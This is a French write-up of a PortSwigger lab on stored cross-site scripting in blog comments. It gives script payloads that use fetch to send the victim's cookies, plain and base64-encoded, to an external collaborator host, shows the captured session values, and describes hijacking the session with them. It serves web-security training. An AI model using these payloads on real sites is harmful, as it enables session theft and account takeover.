---
icon: code
---

# Vol de cookies via XSS

### Exploiting cross-site scripting to steal cookies

{% embed url="https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-stealing-cookies" %}

Le laboratoire présente une vulnérabilité XSS stockée dans la fonction des commentaires du blog. Un utilisateur victime consulte les commentaires après leur publication. L’objectif pédagogique est de comprendre comment une injection côté client peut conduire à l’exfiltration d’informations de session et comment s’en protéger.

Le champ de commentaire n’applique pas d’encodage ni d’échappement suffisants pour les entrées utilisateur, permettant l’injection de contenu interprété par le navigateur lorsqu’un autre utilisateur affiche la page.

```javascript
<script>alert(0)</script>
```

<figure><img src="../../.gitbook/assets/image (420).png" alt="" width="527"><figcaption></figcaption></figure>

Nous utilisons `fetch` pour effectuer des requêtes :

```javascript
<script>
  fetch("https://o0ppmd5fv2hmt8tb190bl5cy4pagy9my.oastify.com/" + "/jordan");
</script>
```

La requête arrive bien sur l’infrastructure d’écoute.

<figure><img src="../../.gitbook/assets/image (421).png" alt=""><figcaption></figcaption></figure>

Nous envoyons le cookie de session :

```javascript
<script>
  fetch("https://3gk42slubhx19n9qhogq1ksdk4qvep2e.oastify.com?cookie=" + document.cookie);
</script>
```

<figure><img src="../../.gitbook/assets/image (422).png" alt=""><figcaption></figcaption></figure>

```
secret=QplRMu1d8Cvif8Ai7En7j3ADRb0DZxa0;
session=sw0gW8IuyBITTD0ChgDydWcmuFx5J79D
```

Nous remplaçons ensuite le cookie de session.

<figure><img src="../../.gitbook/assets/image (423).png" alt=""><figcaption></figcaption></figure>

On peut aussi encoder le contenu en base64 avant envoi :

```javascript
<script>
  fetch("https://3gk42slubhx19n9qhogq1ksdk4qvep2e.oastify.com?cookie=" + btoa(document.cookie));
</script>
```
